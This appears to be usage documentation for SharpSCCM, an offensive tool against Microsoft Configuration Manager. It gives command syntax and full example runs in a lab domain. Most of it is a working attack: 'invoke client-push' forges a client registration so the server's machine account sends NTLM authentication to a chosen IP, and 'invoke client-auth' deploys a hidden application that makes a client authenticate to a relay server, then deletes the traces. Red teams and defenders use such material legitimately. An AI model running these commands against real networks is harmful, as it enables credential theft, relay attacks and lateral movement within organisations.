# Command Line
`SharpSCCM.exe <server> <sitecode> [command] [options]`

All commands and subcommands have a help page that is automatically generated using the System.CommandLine library. Help pages can be accessed by entering any SharpSCCM command followed by `-h`, `--help`, `/h`, `/?`, or `-?`. Required positional arguments are shown within angle brackets and options are shown within square brackets. SharpSCCM supports command line tab completion with dotnet-suggest. For more information, see https://github.com/dotnet/command-line-api/blob/main/docs/Features-overview.md.

### Required Arguments
The `server` and `sitecode` arguments **must** be supplied, except when running the `local` subcommand.
```
  <server>    The FQDN or NetBIOS name of the Configuration Manager server to connect to
  <sitecode>  The site code of the Configuration Manager server (e.g., PS1)
```

# Subcommands
```
  add     A group of commands that add objects to other objects (e.g., add device to collection)
  get     A group of commands that query certain objects and display their contents
  invoke  A group of commands that execute actions on the server
  local   A group of commands to interact with the local workstation/server
  new     A group of commands that create new objects on the server
  remove  A group of commands that deletes objects from the server
```

# Examples
### Local client information
Get the primary Management Point and Site Code for the local host

 &nbsp; &nbsp;`SharpSCCM.exe local siteinfo`

```
PS C:\Users\cave.johnson.APERTURE\SharpSCCM\bin\x64\Release> .\SharpSCCM.exe local siteinfo  
[+] Connecting to \\localhost\root\ccm  
[+] Executing WQL query: SELECT Name,CurrentManagementPoint FROM SMS_Authority  
-----------------------------------  
SMS_Authority  
-----------------------------------  
CurrentManagementPoint: atlas.aperture.sci  
Name: SMS:PS1  
-----------------------------------  
```

### Actions against the server (medium integrity context)
Coerce NTLM authentication from the client push installation and management point machine account

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> invoke client-push`

```
PS C:\Users\cave.johnson.APERTURE\SharpSCCM\bin\x64\Release> .\SharpSCCM.exe atlas ps1 invoke client-push -t 192.168.57.130
[+] Discovering local properties for client registration request
[+] Modifying client registration request properties
  ClientFqdn: 192.168.57.130
  NetBiosName: 192.168.57.130
  SiteCode: ps1

[+] Registration Request Body:
<ClientRegistrationRequest>
  <Data HashAlgorithm="1.2.840.113549.1.1.11" SMSID="" RequestType="Registration" TimeStamp="2022-05-27T20:05:10Z">
    <AgentInformation AgentIdentity="CCMSetup.exe" AgentVersion="5.00.8325.0000" AgentType="0" />
    <Certificates>
      <Signing Encoding="HexBinary" KeyType="1">308202EB308201D3A003020102020900C3AB2DA98EA6E5F8300D06092A864886F70D01010B0500301B3119301706035504031310436F6E6669674D677220436C69656E74301E170D3232303532373230303531305A170D3233303532373230303531305A301B3119301706035504031310436F6E6669674D677220436C69656E7430820122300D06092A864886F70D01010105000382010F003082010A0282010100DA83D231AF0EDBE9EBEA099C56AC9D4248F377979A389C7817A72272273BC57B10317796768CCB5D7DB68D2B437F9B98D823D9805D2AC00290AAEA78A99677E35EE33C65D3AC3370C03C42C972485D99BB20475FF5AA7512722EFB955559B81E62F322FAD3B1A72DFF91E493B285A6AF69DE71C5002A5545E3AFFF8447C9A85E98518BF08C6F83A18A587C4D6D14FF34B0BEE91CD3D5A89582799A2BE4C467247B472C886BB64918044E98615D736A99ED25FB95B39F8E64B7D9E48F60FAD967AFA64F69E5858C8438DBC50B543248724E9107F2935379986E7AA6B3187F7BAF24F217A3DF2F011DF804E64A1F5B3A7BDFD63D0E205B0C0C72980CFF93C416B50203010001A3323030300B0603551D0F04040302049030210603551D250101FF0417301506092B060104018237650206082B06010401823765300D06092A864886F70D01010B05000382010100A65760D3C752E23881F0B5430D5C49780CAEA0A3BFE424134A18B393F0F0ADC490C0391815E137234D24FA16A615053A640648993E05870C7AA2A00DEDCC15864C08BE0C416589574AC476314170D2E4BB540A49D006AEB2736AAC384882E831A219145B1A4976D0AFC278680958DFD966382A495360936F2CAE640BBD5D87D44D58BA8990BAE5D65603E40E021E0502171ECF56EB5B791C9A7412D02DF8568DCB68FE52D10AA689388183398E7C1E8CE8B4C5906572FBDBAF08E103FAA0FB91B960A0066C88A369460856CF2F11DDA80C77945111563C5FCCA8C1AF46E378A6B5A00DEEC75F2D8569895EC5531CFD3F72C83F9CAF7548272ABB2F812D5E16A5</Signing>
    </Certificates>
    <DiscoveryProperties>
      <Property Name="Netbios Name" Value="192.168.57.130" />
      <Property Name="FQ Name" Value="192.168.57.130" />
      <Property Name="Locale ID" Value="1033" />
      <Property Name="InternetFlag" Value="0" />
    </DiscoveryProperties>
  </Data>
  <Signature>
    <SignatureValue>0D2554AB99E9E7738EE9867675D590E29BD7BB7E40C1FE44F5ED81EA801D0F68BBD21CB8B4D59B069C3350D47CE9CC7AEEC6371658E7286F2074D26ABC2CFA162F53F77E3C52CA7F7B4EB57016A5343D87DDFD616295EEC1B29BE3FA0B86A6BE67FC7464147BB9F9E6DE4A83789D6E45297B050079F961A4E02E4959B9A74F89FFF3783E311DAD24E66C3E3522E75844B5805E0D206465BAD5D43D6C7F44AFFCC6B1E8D22278A6594E4AE8F3F3D5B501060B4EDC3D795F57834A393AD0F1D83F4E556905B5B0032590DCED50243C47FB8E1BADED2A531D810B4B95D2F02269E5A9811A3A9FE7DC653C88E54FD93A4EB63D48842955DFDC1B3135BD4007800272</SignatureValue>
  </Signature>
</ClientRegistrationRequest>
[+] Sending HTTP registration request to atlas:80
[+] Received unique GUID for new device: GUID:19B65F3B-AAD8-41C1-B4BE-E6917FA0B8BE
[+] Discovering local properties for DDR inventory report
[+] Modifying DDR and inventory report properties
[+] Discovered PlatformID: Microsoft Windows NT Server 10.0
[+] Modified PlatformID: Microsoft Windows NT Workstation 2010.0
[+] DDR Body:
<Report>
  <ReportHeader>
    <Identification>
      <Machine>
        <ClientInstalled>0</ClientInstalled>
        <ClientType>1</ClientType>
        <ClientID>GUID:19B65F3B-AAD8-41C1-B4BE-E6917FA0B8BE</ClientID>
        <ClientVersion>5.00.8325.0000</ClientVersion>
        <NetBIOSName>192.168.57.130</NetBIOSName>
        <CodePage>437</CodePage>
        <SystemDefaultLCID>1033</SystemDefaultLCID>
        <Priority />
      </Machine>
    </Identification>
    <ReportDetails>
      <ReportContent>Inventory Data</ReportContent>
      <ReportType>Full</ReportType>
      <Date>20220527130516.965000-420</Date>
      <Version>1.0</Version>
      <Format>1.1</Format>
    </ReportDetails>
    <InventoryAction ActionType="Predefined">
      <InventoryActionID>{00000000-0000-0000-0000-000000000003}</InventoryActionID>
      <Description>Discovery</Description>
      <InventoryActionLastUpdateTime>20220527130516.965000+000</InventoryActionLastUpdateTime>
    </InventoryAction>
  </ReportHeader>
  <ReportBody />
</Report>

[+] Inventory Report Body:
<root>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="CCM_ComputerSystem" ParentClass="CCM_ComputerSystem">
    <CCM_ComputerSystem>
      <Domain>APERTURE</Domain>
    </CCM_ComputerSystem>
  </Instance>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="CCM_Client" ParentClass="CCM_Client">
    <CCM_Client>
      <ClientIdChangeDate>05/27/2022 13:05:16</ClientIdChangeDate>
      <ClientVersion>5.00.8325.0000</ClientVersion>
      <PreviousClientId>Unknown</PreviousClientId>
    </CCM_Client>
  </Instance>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="SMS_Authority" ParentClass="SMS_Authority">
    <SMS_Authority />
  </Instance>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="CCM_ADSiteInfo" ParentClass="CCM_ADSiteInfo">
    <CCM_ADSiteInfo>
      <ADSiteName>Default-First-Site-Name</ADSiteName>
    </CCM_ADSiteInfo>
  </Instance>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="CCM_ExtNetworkAdapterConfiguration" ParentClass="CCM_ExtNetworkAdapterConfiguration">
    <CCM_ExtNetworkAdapterConfiguration>
      <FQDN>192.168.57.130</FQDN>
    </CCM_ExtNetworkAdapterConfiguration>
  </Instance>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="Win32_ComputerSystemProduct" ParentClass="Win32_ComputerSystemProduct">
    <Win32_ComputerSystemProduct>
      <IdentifyingNumber>VMware-56 4d b4 67 f6 67 4a 79-d1 96 f0 95 7a d1 0c fa</IdentifyingNumber>
      <Name>VMware7,1</Name>
      <UUID>67B44D56-67F6-794A-D196-F0957AD10CFA</UUID>
      <Version>None</Version>
    </Win32_ComputerSystemProduct>
  </Instance>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="CCM_DiscoveryData" ParentClass="CCM_DiscoveryData">
    <CCM_DiscoveryData>
      <PlatformID>Microsoft Windows NT Workstation 2010.0</PlatformID>
    </CCM_DiscoveryData>
  </Instance>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="CCM_NetworkAdapterConfiguration" ParentClass="CCM_NetworkAdapterConfiguration">
    <CCM_NetworkAdapterConfiguration>
      <IPSubnet>192.168.57.0</IPSubnet>
      <IPSubnet>254.128.0.0</IPSubnet>
    </CCM_NetworkAdapterConfiguration>
  </Instance>
  <Instance Content="New" Namespace="\\192.168.57.130\root\ccm" Class="Win32_NetworkAdapterConfiguration" ParentClass="Win32_NetworkAdapterConfiguration">
    <Win32_NetworkAdapterConfiguration>
      <IPAddress>192.168.57.101</IPAddress>
      <IPAddress>fe80::c98f:c836:544b:dec2</IPAddress>
      <Index>2</Index>
      <MACAddress>00:0C:29:D1:0C:FA</MACAddress>
    </Win32_NetworkAdapterConfiguration>
  </Instance>
</root>

[+] Sending DDR from GUID:19B65F3B-AAD8-41C1-B4BE-E6917FA0B8BE to MP_DdrEndpoint endpoint on atlas:ps1 and requesting client installation on 192.168.57.130
```

### Actions against the server (high integrity context)


### Actions against the server (SCCM admin context)
Request NTLM authentication from the logged on user or machine account for an SCCM client

 &nbsp; &nbsp;`SharpSCCM.exe <server> <sitecode> invoke client-auth -d <device_name> -r <relay_server_ip>`

```
PS C:\Users\cave.johnson.APERTURE\SharpSCCM\bin\x64\Release> .\SharpSCCM.exe atlas ps1 invoke client-auth -d "GLADOS" -r 192.168.57.130
[+] Connecting to \\atlas\root\SMS\site_ps1
[+] Creating new device collection: Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Adding GLADOS to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Added GLADOS to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Waiting 15s for collection to populate
[+] Creating new application: Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Updated application to hide it from the Configuration Manager console
[+] Updated application to run in the context of the logged on user
[+] Creating new deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Found 1 applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Found 1 collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Waiting 30s for new deployment to become available
[+] Forcing all members of Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137 to check for updates and execute any new applications available
[+] Waiting 1m for NTLM authentication
[+] Cleaning up
[+] Found deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Deleted deployment of Application_e670c053-74ef-49b4-8ef6-5509f41b0729 to Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Found 1 applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Deleted all applications named Application_e670c053-74ef-49b4-8ef6-5509f41b0729
[+] Found 1 collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Deleted all collections named Devices_3f4f3f8f-0463-4f6b-b951-2bbdc012e137
[+] Done!
```
